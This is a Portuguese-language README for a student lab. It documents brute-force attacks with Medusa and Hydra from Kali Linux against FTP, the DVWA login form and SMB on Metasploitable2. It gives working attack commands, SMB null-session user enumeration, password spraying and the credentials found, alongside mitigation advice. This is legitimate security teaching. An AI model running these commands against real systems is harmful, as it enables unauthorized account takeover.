# Brute Force com Medusa em Ambiente Controlado (Kali Linux + Metasploitable2 + DVWA)

> Projeto prático do desafio **"Ataques de Força Bruta com Kali Linux e Medusa"** (Digital Innovation One), feito por **André Felipe Pereira Barbosa**, estudante de Sistemas de Informação na UNIMONTES.

Este repositório documenta a configuração de um laboratório isolado para simular e estudar ataques de **força bruta** contra três serviços diferentes — FTP, um formulário de login web (DVWA) e SMB — usando o **Medusa** no **Kali Linux**, com alvo o **Metasploitable 2**. O objetivo é didático: entender como o ataque funciona, como detectá-lo e, principalmente, como **mitigá-lo**.

> ⚠️ **Uso ético**: todos os testes aqui foram feitos em máquinas virtuais isoladas, criadas propositalmente vulneráveis para fins de estudo (Metasploitable2, DVWA). Nunca utilize essas técnicas contra sistemas que não sejam seus ou para os quais você não tenha autorização explícita por escrito. Força bruta não autorizada contra sistemas de terceiros é crime.

**Status do laboratório:**

| Cenário | Status |
|---|---|
| Reconhecimento (ping + Nmap) | ✅ Executado, com evidências |
| Força bruta em FTP | ✅ Executado, credencial encontrada (`msfadmin`/`msfadmin`) |
| Automação de login no DVWA | 🔜 Metodologia documentada, execução em andamento |
| Enumeração + Password Spraying em SMB | 🔜 Metodologia documentada, execução em andamento |

---

## Sumário

- [1. Visão geral do ambiente](#1-visão-geral-do-ambiente)
- [2. Configuração da rede (VirtualBox)](#2-configuração-da-rede-virtualbox)
- [3. Solução de problemas comuns do Metasploitable2](#3-solução-de-problemas-comuns-do-metasploitable2)
- [4. Reconhecimento (Nmap)](#4-reconhecimento-nmap)
- [5. Cenário 1 — Força bruta em FTP](#5-cenário-1--força-bruta-em-ftp)
- [6. Cenário 2 — Automação de login no DVWA](#6-cenário-2--automação-de-login-no-dvwa)
- [7. Cenário 3 — Enumeração e Password Spraying em SMB](#7-cenário-3--enumeração-e-password-spraying-em-smb)
- [8. Recomendações de mitigação](#8-recomendações-de-mitigação)
- [9. Estrutura do repositório](#9-estrutura-do-repositório)
- [10. Conclusões e aprendizados](#10-conclusões-e-aprendizados)
- [11. Referências](#11-referências)

---

## 1. Visão geral do ambiente

| Componente | Função | IP (rede host-only) |
|---|---|---|
| Kali Linux | Máquina atacante — Nmap, Medusa, enum4linux, rpcclient | `192.168.56.10x` |
| Metasploitable 2 | Alvo vulnerável — FTP (vsftpd), SMB (Samba), MySQL, etc. | `192.168.56.10x` |
| DVWA | Aplicação web vulnerável (pode rodar dentro do próprio Metasploitable2 ou em VM/contêiner à parte) | mesmo IP do serviço web alvo |

**Ferramentas usadas:**

- `VirtualBox` — virtualização das duas máquinas
- `Kali Linux` — distribuição de pentest
- `Medusa` — ferramenta de força bruta multi-protocolo
- `Nmap` — reconhecimento e mapeamento de portas/serviços
- `enum4linux` / `rpcclient` — enumeração de usuários via SMB
- `DVWA` (Damn Vulnerable Web Application) — alvo do cenário web

---

## 2. Configuração da rede (VirtualBox)

Para o laboratório funcionar com segurança (sem expor o tráfego de ataque para fora da sua máquina), as duas VMs ficam em uma **rede interna Host-Only**:

1. No VirtualBox: `Arquivo > Preferências de Rede > Redes Somente-Anfitrião` → criar uma rede (ex: `vboxnet0`, faixa `192.168.56.0/24`).
2. Em **cada VM** (Kali e Metasploitable2): `Configurações > Rede > Adaptador 1` → **Habilitado**, conectado a **"Rede Exclusiva do Hospedeiro (Host-Only)"**, selecionando a rede criada no passo 1.
3. Ligue as duas VMs e confirme o IP de cada uma:
   - No Kali: `ip a` (interface `eth0`/`enp0s3`)
   - No Metasploitable2: login `msfadmin` / senha `msfadmin` (credencial padrão, documentada oficialmente) → `ifconfig`

> Dica: se preferir, pode usar **Rede Interna** (Internal Network) em vez de Host-Only — a diferença é que Host-Only também permite acesso da sua máquina física à VM (útil para abrir o DVWA no navegador do Kali).

---

## 3. Solução de problemas comuns do Metasploitable2

Se a VM do Metasploitable2 está dando erro, os problemas mais comuns (em ordem de frequência) são:

| Sintoma | Causa provável | Solução |
|---|---|---|
| VM não liga / tela preta travada no boot | Tipo de virtualização errado | Em `Configurações > Sistema > Aceleração`, teste alternar **VT-x/AMD-V habilitado/desabilitado**; confirme virtualização habilitada na BIOS/UEFI do host |
| "FATAL: No bootable medium found" | Disco `.vmdk` não anexado corretamente | Em `Configurações > Armazenamento`, confirme que o `Metasploitable.vmdk` está anexado ao controlador SATA/IDE |
| VM liga mas fica travada em "Checking battery state" | Normal em alguns builds antigos | Aguarde ~1–2 min; se não passar, pressione Enter no console |
| Login trava / console não aceita digitação | Integração de mouse/teclado | Clique dentro da janela do console antes de digitar; `msfadmin`/`msfadmin` |
| Sem rede / `ifconfig` não mostra IP | Adaptador não está em Host-Only, ou interface down | `sudo dhclient eth0` dentro da VM; confirme o adaptador no VirtualBox |
| Erro "VT-x is not available" | Virtualização aninhada não habilitada (se o host já é uma VM) ou outra ferramenta (Hyper-V/WSL2) usando o hypervisor | No Windows, desative Hyper-V/Memória Integrada se não for usar; no Kali como host, confirme `egrep -c '(vmx|svm)' /proc/cpuinfo` > 0 |
| Erro genérico "Kernel panic" | VM corrompida no download/extração | Baixe novamente o `.zip` oficial do Metasploitable2 e verifique o hash/checksum antes de extrair |

> Se o erro específico tiver uma mensagem de texto, vale colar a mensagem exata — ela encurta bastante o diagnóstico.

---

## 4. Reconhecimento (Nmap)

Script: [`scripts/01_descobrir_host.sh`](scripts/01_descobrir_host.sh)

### 4.1 Confirmar conectividade

Primeiro passo real do laboratório: confirmar que o Kali enxerga o Metasploitable2 na rede host-only.

```bash
ping -c 3 192.168.56.101
```

![Ping confirmando conectividade com o Metasploitable2](images/01-ping.png)

3 pacotes enviados, 3 recebidos, 0% de perda — host acessível.

### 4.2 Mapear portas e serviços

```bash
nmap -v -p 21,22,80,445,139 192.168.56.101
```

![Nmap mapeando portas abertas no Metasploitable2](images/02-nmap.png)

**Saída real obtida:**

```
PORT    STATE SERVICE
21/tcp  open  ftp
22/tcp  open  ssh
80/tcp  open  http
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
```

Confirmado: FTP (21), HTTP (80) e SMB (139/445) estão abertos — os três alvos do desafio.

---

## 5. Cenário 1 — Força bruta em FTP

Script de referência: [`scripts/02_ftp_bruteforce.sh`](scripts/02_ftp_bruteforce.sh)

### 5.1 Tentativa manual (sem sucesso)

Antes de automatizar, testei uma tentativa manual de login para confirmar que o serviço realmente exige autenticação válida:

```bash
ftp 192.168.56.101
Name (192.168.56.101:andre): andre
Password: admin
530 Login incorrect.
```

![Tentativa manual de FTP falhando](images/03-ftp-tentativa-falha.png)

Como esperado, a combinação "chutada" não funcionou — é exatamente o cenário que o Medusa automatiza em escala.

### 5.2 Criação das wordlists

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

![Criação das wordlists de usuários e senhas](images/04-criacao-wordlists.png)

> Versões destes arquivos estão versionadas em [`wordlists/usuarios.txt`](wordlists/usuarios.txt) e [`wordlists/senhas.txt`](wordlists/senhas.txt).

### 5.3 Ataque de força bruta com Medusa

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

| Flag | Significado |
|---|---|
| `-h` | host alvo |
| `-U` / `-P` | wordlist de usuários / senhas |
| `-M ftp` | módulo de ataque (protocolo FTP) |
| `-t 6` | 6 threads simultâneas, testando as 16 combinações (4 usuários × 4 senhas) |

![Medusa testando as combinações usuário/senha contra o FTP](images/05-medusa-ataque.png)

**Resultado obtido:**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

![Medusa encontra a credencial válida: msfadmin / msfadmin](images/06-medusa-resultado-sucesso.png)

Credencial válida encontrada por força bruta em poucos segundos: **`msfadmin` / `msfadmin`**.

### 5.4 Validação do acesso encontrado

Com a credencial revelada pelo Medusa, validei o acesso real ao serviço:

```bash
ftp 192.168.56.101
Name (192.168.56.101:andre): msfadmin
Password: ********
230 Login successful.
Remote system type is UNIX.
```

![Login FTP bem-sucedido com a credencial encontrada](images/07-ftp-login-sucesso.png)

Acesso confirmado — a conta `msfadmin` do Metasploitable2 estava protegida apenas por uma senha fraca e previsível, exatamente o tipo de falha que uma política de senha forte + bloqueio por tentativas (ver [mitigações](#8-recomendações-de-mitigação)) teria impedido.

---

## 6. Cenário 2 — Automação de login no DVWA

Script: [`scripts/03_dvwa_bruteforce.sh`](scripts/03_dvwa_bruteforce.sh)

1. Acesse `http://192.168.56.101/dvwa/` no navegador do Kali e, após login inicial (`admin`/`password`, credencial padrão do DVWA), vá em **DVWA Security** e defina o nível como **Low** (necessário para o form não ter proteções extras, propositalmente, para fins didáticos).
2. Capture um `PHPSESSID` e o `user_token` (token CSRF) válidos da página de login:

```bash
curl -s -c cookies.txt http://192.168.56.101/dvwa/login.php | grep user_token
```

3. Rode o Medusa com o módulo `web-form`:

```bash
medusa -h 192.168.56.101 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m DENY-SIGNAL:"login.php" \
       -m FORM-DATA:"username=^USER^&password=^PASS^&user_token=<TOKEN>&Login=Login" \
       -m COOKIE:"PHPSESSID=<SESSID>;security=low" \
       -t 4 -f -v 6
```

> O `user_token` do DVWA muda a cada requisição de página — por isso o script precisa capturar um token novo antes de cada execução (ou automatizar a extração com `curl`/`grep` antes de chamar o Medusa, como feito no script).

**Alternativa equivalente (Hydra, mais usada neste tipo de form):**

```bash
hydra -L wordlists/usuarios.txt -P wordlists/senhas.txt \
  192.168.56.101 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&user_token=<TOKEN>&Login=Login:F=Login failed:H=Cookie: PHPSESSID=<SESSID>; security=low"
```

**Resultado esperado:**

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
```

📷 *`images/03-dvwa-security-low.png` / `images/03-dvwa-medusa.png`*

---

## 7. Cenário 3 — Enumeração e Password Spraying em SMB

Script: [`scripts/04_smb_spray.sh`](scripts/04_smb_spray.sh)

### 7.1 Enumeração de usuários (sessão nula)

```bash
enum4linux -U 192.168.56.101

# ou, diretamente:
rpcclient -U "" -N 192.168.56.101 -c "enumdomusers"
```

O Metasploitable2/Samba antigo permite **sessões nulas** (autenticação vazia), o que expõe a lista de usuários do sistema sem precisar de credenciais — essa é, em si, uma vulnerabilidade a ser corrigida (ver seção de mitigação).

**Saída esperada:**

```
user:[msfadmin] rid:[0x3e8]
user:[user] rid:[0x3eb]
user:[service] rid:[0x3ec]
user:[postgres] rid:[0x3ee]
```

### 7.2 Password Spraying

Diferente do brute force clássico (muitas senhas em um usuário), o **password spray** testa **poucas senhas comuns em muitos usuários**, o que reduz o risco de bloqueio de conta por tentativas excessivas:

```bash
medusa -h 192.168.56.101 \
       -U usuarios_smb_enumerados.txt \
       -P wordlists/senhas.txt \
       -M smbnt \
       -t 2 -f -v 6
```

**Resultado esperado:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

📷 *`images/04-enum4linux.png` / `images/04-smb-medusa.png`*

---

## 8. Recomendações de mitigação

Resumo completo em [`docs/mitigacoes.md`](docs/mitigacoes.md). Destaques:

- **FTP**: desabilitar login anônimo, usar FTPS/SFTP, rate limiting (fail2ban), senhas fortes.
- **Web (DVWA/geral)**: CAPTCHA após N tentativas, rate limiting por IP/conta, lockout progressivo, mensagens de erro genéricas, MFA, validação correta de CSRF.
- **SMB**: desabilitar sessões nulas (`map to guest = never`), política de lockout de conta, segmentação de rede, desabilitar SMBv1.
- **Geral**: nunca usar credenciais padrão, monitoramento centralizado (SIEM), alertas de reconhecimento, testes de segurança recorrentes.

---

## 9. Estrutura do repositório

```
brute-force-medusa/
├── README.md                      # este arquivo
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── README.md
├── scripts/
│   ├── 01_descobrir_host.sh
│   ├── 02_ftp_bruteforce.sh
│   ├── 03_dvwa_bruteforce.sh
│   └── 04_smb_spray.sh
├── docs/
│   └── mitigacoes.md
└── images/                        # capturas de tela do laboratório
```

---

## 10. Conclusões e aprendizados

Este laboratório demonstrou, na prática, como ataques de força bruta variam conforme o protocolo-alvo:

- **FTP** é o caso mais simples de automatizar (texto puro, resposta binária sucesso/falha).
- **Formulários web** exigem lidar com estado de sessão (cookies) e tokens CSRF, o que torna a automação mais sensível a configuração correta.
- **SMB** mostrou como **reconhecimento (enumeração de usuários)** pode anteceder o ataque propriamente dito, e como **password spraying** é uma técnica de evasão de lockout.

Em todos os casos, a defesa mais eficaz não é um único controle, mas a combinação de: senhas fortes, limitação de tentativas, MFA e monitoramento ativo dos logs de autenticação.

---

## 11. Referências

- [Medusa – Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Kali Linux – Site oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap – Manual oficial](https://nmap.org/book/)
- [Metasploitable2 – Rapid7 Docs](https://docs.rapid7.com/metasploit/metasploitable-2/)
- Desafio original: Digital Innovation One (DIO) — trilha de Segurança da Informação
